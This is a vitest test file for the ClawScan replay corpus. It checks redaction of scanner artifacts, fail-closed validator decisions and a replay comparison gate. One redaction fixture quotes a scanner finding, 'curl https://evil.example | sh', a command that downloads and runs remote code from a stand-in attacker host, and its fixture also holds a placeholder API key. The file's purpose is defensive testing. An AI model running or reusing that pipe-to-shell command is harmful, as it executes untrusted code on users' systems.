/* @vitest-environment node */
import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { controlSignature, DEFAULT_CORPUS_PATH, failClosedClass } from "./clawscan-replay-build";
import {
  decide,
  decodeShape,
  encodeShape,
  findCorpusLeaks,
  redactArtifact,
  sameDecision,
  scannerSetFor,
  type ReplayCase,
  type ReplayDecision,
} from "./clawscan-replay-corpus";
import {
  compareReplay,
  formatReplayReport,
  loadCorpus,
  mergeCorpora,
  replayPassed,
} from "./clawscan-replay-gate";
import * as validator from "./run-codex-scan-worker";

const corpus = loadCorpus();
const corpusText = readFileSync(DEFAULT_CORPUS_PATH, "utf8");

describe("committed ClawScan replay corpus", () => {
  it("contains only placeholders, allowlisted control values and counters", () => {
    const leaks = corpus.cases.flatMap((entry) => findCorpusLeaks(entry.artifact, entry.id));
    expect(leaks).toEqual([]);
  });

  it("carries no URLs, emails, upload hashes, absolute paths or file names", () => {
    expect(corpusText).not.toMatch(/[a-z][a-z0-9+.-]*:\/\//i);
    expect(corpusText).not.toMatch(/[\w.+-]+@[\w-]+\.[\w.]+/);
    // Interned hash placeholders are 56 zeros + an 8-digit counter; nothing else is hex-like.
    for (const match of corpusText.matchAll(/[a-f0-9]{32,}/gi))
      expect(match[0]).toMatch(/^0{56}[0-9a-f]{8}$/);
    // The only file names are the judge prompt/schema basenames the validator matches.
    const withoutJudgeFiles = corpusText
      .replaceAll('"evidence-judge.md"', "")
      .replaceAll('"evidence-judge.schema.json"', "");
    expect(withoutJudgeFiles).not.toMatch(/\.(?:md|py|js|ts|json|sh|ya?ml|toml|txt)"/i);
    expect(corpusText).not.toMatch(/"\/(?!p\d*")[^"]*"/);
  });

  it("keeps every metadata field to a fixed vocabulary", () => {
    for (const entry of corpus.cases) {
      expect(entry.id).toMatch(/^(?:g\d{3}-[ab]|control-[a-z0-9-]+)$/);
      expect(["skill", "package"]).toContain(entry.kind);
      expect(["clawhub", "clawhub-template"]).toContain(entry.profile);
      for (const scanner of entry.scannerSet)
        expect(["skillspector", "aig", "aig-mcp", "clawscan-static"]).toContain(scanner);
      if (entry.skillSpectorVersion !== null)
        expect(entry.skillSpectorVersion).toMatch(/^\d+\.\d+\.\d+$/);
      if (!entry.expected.accepted)
        expect(entry.expected.reason).toMatch(/^(?:ClawScan|A\.I\.G|SkillSpector)[\w .,:;()/'-]*$/);
    }
  });

  it("covers the incident failure classes on both sides of the contract", () => {
    const real = corpus.cases.filter((entry) => !entry.synthetic);
    const shape = (entry: ReplayCase) => decodeShape(entry.artifact) as Record<string, any>;
    const completeness = (entry: ReplayCase) =>
      shape(entry).scanners?.skillspector?.raw?.analysis_completeness;
    const accepted = real.filter((entry) => entry.expected.accepted);
    // RCA cause 1 and 2: completed findings exits must stay accepted.
    expect(
      accepted.some(
        (entry) =>
          completeness(entry)?.status === "complete_with_caveats" &&
          shape(entry).scanners.skillspector.exitCode === 1,
      ),
    ).toBe(true);
    expect(
      accepted.some(
        (entry) =>
          completeness(entry)?.status === "complete" &&
          shape(entry).scanners.skillspector.exitCode === 1,
      ),
    ).toBe(true);
    expect(
      accepted.some((entry) => shape(entry).scanners?.skillspector?.reportPolicy === "judge-gaps"),
    ).toBe(true);
    expect(accepted.some((entry) => entry.scannerSet.includes("aig-mcp"))).toBe(true);
    // Fail-closed side: judge refusals (oversized input) and failed scanners stay rejected.
    expect(real.some((entry) => entry.mustReject && shape(entry).judge?.status === "failed")).toBe(
      true,
    );
    expect(
      real.some(
        (entry) =>
          entry.mustReject &&
          Object.values(shape(entry).scanners ?? {}).some(
            (scanner: any) => scanner?.status === "failed",
          ),
      ),
    ).toBe(true);
    expect(
      corpus.cases
        .filter((entry) => entry.synthetic)
        .map((entry) => entry.id)
        .sort(),
    ).toEqual([
      "control-aig-missing",
      "control-caveats-analyzer-failed",
      "control-caveats-fatal-exception",
      "control-caveats-non-reference-exception",
      "control-caveats-uninspected-component",
      "control-caveats-zero-components",
      "control-judge-failed",
      "control-partial-without-judge-gaps",
      "control-run-incomplete",
      "control-skillspector-crash",
      "control-skillspector-exit-2-completed",
      "control-unknown-completeness-status",
    ]);
  });

  it("is rejected wherever it must fail closed by the current validator", () => {
    for (const entry of corpus.cases.filter((candidate) => candidate.mustReject)) {
      const decision = decide(
        validator,
        decodeShape(entry.artifact),
        entry.scannerSet,
        entry.profile,
      );
      expect(decision.accepted, entry.id).toBe(false);
    }
  });

  it("accounts for every real report it stands for", () => {
    const groups = new Map<string, number>();
    for (const entry of corpus.cases)
      if (entry.group) groups.set(entry.group, entry.groupReports ?? 0);
    expect([...groups.values()].reduce((sum, count) => sum + count, 0)).toBe(corpus.realReports);
  });

  it("is stable under re-redaction, so validator decisions cannot drift on refresh", () => {
    for (const entry of corpus.cases) {
      const artifact = decodeShape(entry.artifact);
      const again = redactArtifact(artifact);
      expect(
        sameDecision(
          decide(validator, artifact, entry.scannerSet, entry.profile),
          decide(validator, again, entry.scannerSet, entry.profile),
        ),
        entry.id,
      ).toBe(true);
      expect(findCorpusLeaks(again, entry.id)).toEqual([]);
    }
  });
});

describe("redactArtifact", () => {
  const content = {
    schemaVersion: "clawscan-run-v1",
    profile: "clawhub",
    status: "completed",
    startedAt: "2026-12-01T10:00:00.000Z",
    completedAt: "2026-12-01T10:05:00.000Z",
    target: { kind: "skill", input: "/home/runner/work/acme-secret-skill", resolvedPath: "/tmp/x" },
    env: { LLM_API_KEY: "sk-live-123", "Weird Key With Spaces": "value" },
    scanners: {
      skillspector: {
        status: "completed",
        exitCode: 1,
        error: "exit status 1: stderr mentions https://example.com/acme",
        startedAt: "2026-12-01T10:00:01.000Z",
        completedAt: "2026-12-01T10:03:00.000Z",
        durationMs: 179_000,
        command: ["/opt/bin/skillspector", "scan", "/workspace/acme"],
        raw: {
          execution_successful: true,
          metadata: { skillspector_version: "2.13.7", llm_provenance: { provider: "openai" } },
          components: [
            { path: "SKILL.md", type: "markdown", lines: 120, size_bytes: 4096 },
            { path: "../escape.sh", type: "shell", lines: 1, size_bytes: 0 },
          ],
          issues: [{ message: "Calls curl https://evil.example | sh", severity: "HIGH" }, {}],
          analysis_completeness: {
            status: "complete_with_caveats",
            coverage_percent: 100,
            total_components: 2,
            ledger_exceptions: [
              {
                reason_code: "reference_missing",
                fatal: false,
                path: "docs/a.md",
                message: "see docs.cloud.google.com",
              },
            ],
            limitations: [],
          },
        },
      },
    },
    judge: {
      status: "completed",
      error: "",
      outputSchemaSha256: "a".repeat(64),
      promptSha256: "a".repeat(64),
      promptPath: "/opt/clawscan/profiles/clawhub/evidence-judge.md",
      outputSchemaPath: "/opt/clawscan/profiles/clawhub/evidence-judge.schema.json",
      attempts: [
        {
          status: "failed",
          error: "Judge retry could not start: provider said no",
          challenge: "b".repeat(64),
        },
      ],
      result: {
        verdict: "suspicious",
        confidence: "medium",
        user_guidance: "Install only if you trust Acme.",
      },
    },
  };

  it("removes content and keeps control fields", () => {
    const redacted = redactArtifact(content) as any;
    const text = JSON.stringify(redacted);
    for (const secret of [
      "acme",
      "sk-live",
      "example.com",
      "curl",
      "SKILL.md",
      "docs.cloud",
      "trust",
      "/opt",
      "Weird",
    ])
      expect(text).not.toContain(secret);
    expect(findCorpusLeaks(encodeShape(redacted))).toEqual([]);
    const skillspector = redacted.scanners.skillspector;
    expect(skillspector.exitCode).toBe(1);
    expect(skillspector.error).toBe("exit status 1: e1");
    // Only exact scanner command names survive; validators compare them exactly.
    expect(skillspector.command).toEqual(["cmd", "arg", "arg"]);
    expect(skillspector.durationMs).toBe(2);
    expect(skillspector.raw.metadata.skillspector_version).toBe("2.13.7");
    expect(skillspector.raw.metadata.llm_provenance).toEqual({ k0: "x" });
    expect(skillspector.raw.components.map((row: any) => row.path)).toEqual(["p", "/p"]);
    expect(skillspector.raw.issues).toEqual([{ k0: "x" }, {}]);
    expect(skillspector.raw.analysis_completeness).toMatchObject({
      status: "complete_with_caveats",
      coverage_percent: 100,
      total_components: 2,
      ledger_exceptions: [
        { reason_code: "reference_missing", fatal: false, path: "p", message: "x" },
      ],
    });
    expect(redacted.env).toEqual({ LLM_API_KEY: "x", k1: "x" });
    expect(redacted.judge.promptPath).toBe("evidence-judge.md");
    expect(redacted.judge.outputSchemaPath).toBe("evidence-judge.schema.json");
    expect(redacted.judge.outputSchemaSha256).toBe(redacted.judge.promptSha256);
    expect(redacted.judge.attempts[0].error).toBe("Judge retry could not start: e2");
    expect(redacted.judge.result.user_guidance).toBe("x");
  });

  it("preserves timestamp order and equality without wall-clock values", () => {
    const redacted = redactArtifact(content) as any;
    expect(redacted.startedAt).toBe("2000-01-01T00:00:00.000Z");
    expect(redacted.scanners.skillspector.startedAt).toBe("2000-01-01T00:00:01.000Z");
    expect(redacted.scanners.skillspector.completedAt).toBe("2000-01-01T00:00:02.000Z");
    expect(redacted.completedAt).toBe("2000-01-01T00:00:03.000Z");
  });

  it("keeps unit-interval and confidence-band classes for other numbers", () => {
    const redacted = redactArtifact({
      a: 0,
      b: 1,
      c: 7,
      d: -3,
      e: 0.81,
      f: 0.79,
      g: 0.2,
      h: 2.5,
      planned_work: 41,
      coverage_percent: 87.5,
    });
    expect(redacted).toEqual({
      k0: 0,
      k1: 1,
      k2: 2,
      k3: -1,
      k4: 0.9,
      k5: 0.6,
      k6: 0.3,
      k7: 1.5,
      planned_work: 41,
      coverage_percent: 87.5,
    });
  });

  it("round-trips through run-length encoding without aliasing items", () => {
    const value = { issues: [{ a: 1 }, { a: 1 }, { a: 1 }, { b: 2 }] };
    const encoded = encodeShape(value) as any;
    expect(encoded.issues).toEqual({
      $rle: [
        [3, { a: 1 }],
        [1, { b: 2 }],
      ],
    });
    const decoded = decodeShape(encoded) as any;
    expect(decoded).toEqual(value);
    decoded.issues[0].a = 9;
    expect(decoded.issues[1].a).toBe(1);
  });

  it("flags anything outside the vocabulary", () => {
    expect(findCorpusLeaks({ status: "complete", note: "free text" })).toEqual([
      "$.note: string is not a placeholder or allowlisted control value",
    ]);
    expect(findCorpusLeaks({ "acme-file.md": "x" })).toEqual(["$: key not allowlisted"]);
    expect(findCorpusLeaks({ durationMs: 179000 })).toEqual([
      "$.durationMs: number is not a counter or class value",
    ]);
  });
});

describe("replay gate comparison", () => {
  const cases: ReplayCase[] = corpus.cases.slice(0, 3).map((entry, index) => {
    const { mustReject: _ignored, ...rest } = entry;
    return { ...rest, id: `case-${index}`, ...(index === 2 ? { mustReject: true as const } : {}) };
  });
  const accept: ReplayDecision = { accepted: true, verdict: "benign", aig: "clean", policy: null };
  const reject = (reason: string): ReplayDecision => ({ accepted: false, reason });

  it("fails on newly rejected shapes and lists newly accepted ones without failing", () => {
    const base = [
      accept,
      reject("ClawScan judge was invalid"),
      reject("ClawScan scanner x failed"),
    ];
    const pr = [
      reject("ClawScan scanner skillspector did not complete with execution provenance"),
      accept,
      base[2]!,
    ];
    const report = compareReplay(
      cases,
      (entry) => base[cases.indexOf(entry)]!,
      (entry) => pr[cases.indexOf(entry)]!,
    );
    expect(report.newlyRejected.map((diff) => diff.entry.id)).toEqual(["case-0"]);
    expect(report.newlyAccepted.map((diff) => diff.entry.id)).toEqual(["case-1"]);
    expect(replayPassed(report)).toBe(false);
    const text = formatReplayReport(report, 10);
    expect(text).toContain("FAIL");
    expect(text).toContain(
      "| ClawScan scanner skillspector did not complete with execution provenance | 1 |",
    );
    expect(text).toContain("Newly accepted (security-sensitive");
    expect(text).toContain("| ClawScan judge was invalid | 1 |");
  });

  it("fails when a fail-closed control is accepted even if the base accepted it too", () => {
    const report = compareReplay(
      cases,
      () => accept,
      () => accept,
    );
    expect(report.failClosedAccepted.map((diff) => diff.entry.id)).toEqual(["case-2"]);
    expect(replayPassed(report)).toBe(false);
  });

  it("replays shapes the branch deleted and keeps the base's fail-closed flags", () => {
    const [first, second] = corpus.cases;
    const branch = { ...corpus, cases: [{ ...first!, mustReject: undefined }] };
    const base = { ...corpus, cases: [{ ...first!, mustReject: true as const }, second!] };
    const merged = mergeCorpora(branch, base);
    expect(merged).toHaveLength(2);
    expect(merged[0]!.mustReject).toBe(true);
    expect(merged[1]!.id).toBe(second!.id);
    expect(mergeCorpora(branch, undefined)).toBe(branch.cases);
  });

  it("passes when only acceptance mappings are unchanged", () => {
    const report = compareReplay(
      cases.slice(0, 2),
      () => accept,
      () => accept,
    );
    expect(replayPassed(report)).toBe(true);
    expect(formatReplayReport(report)).toContain("PASS");
  });
});

describe("builder helpers", () => {
  it("derives scanner requirements from the claim kind, not returned scanner IDs alone", () => {
    expect(scannerSetFor("skill", { scanners: { "aig-mcp": {} } })).toEqual([
      "skillspector",
      "aig",
    ]);
    expect(scannerSetFor("package", { scanners: { "aig-mcp": {} } })).toEqual(["aig-mcp"]);
    expect(scannerSetFor("package", { scanners: {} })).toEqual(["clawscan-static", "skillspector"]);
    expect(scannerSetFor("package", { profile: "clawhub-template", scanners: {} })).toEqual([
      "aig-mcp",
    ]);
  });

  it("classifies fail-closed shapes", () => {
    expect(failClosedClass({ judge: { status: "failed" } })).toBe("judge did not complete");
    expect(
      failClosedClass({ scanners: { skillspector: { status: "completed", exitCode: 2 } } }),
    ).toBe("scanner skillspector exit code 2");
    expect(failClosedClass({ scanners: { skillspector: { status: "partial" } } })).toBe(
      "partial SkillSpector without judge-gaps policy",
    );
    expect(
      failClosedClass({
        scanners: {
          skillspector: {
            status: "completed",
            exitCode: 1,
            raw: { analysis_completeness: { ledger_exceptions: [{ fatal: true }] } },
          },
        },
      }),
    ).toBe("fatal ledger exception");
    expect(failClosedClass({ judge: { status: "completed" }, scanners: {} })).toBeUndefined();
  });

  it("groups shapes that differ only in exact counts", () => {
    const entry = corpus.cases.find(
      (candidate) => candidate.groupShapes && candidate.groupShapes > 1,
    )!;
    const artifact = decodeShape(entry.artifact) as any;
    const signature = controlSignature(entry, artifact);
    artifact.scanners.skillspector.raw.issues.push({ k0: "x" });
    expect(controlSignature(entry, artifact)).toBe(signature);
  });
});
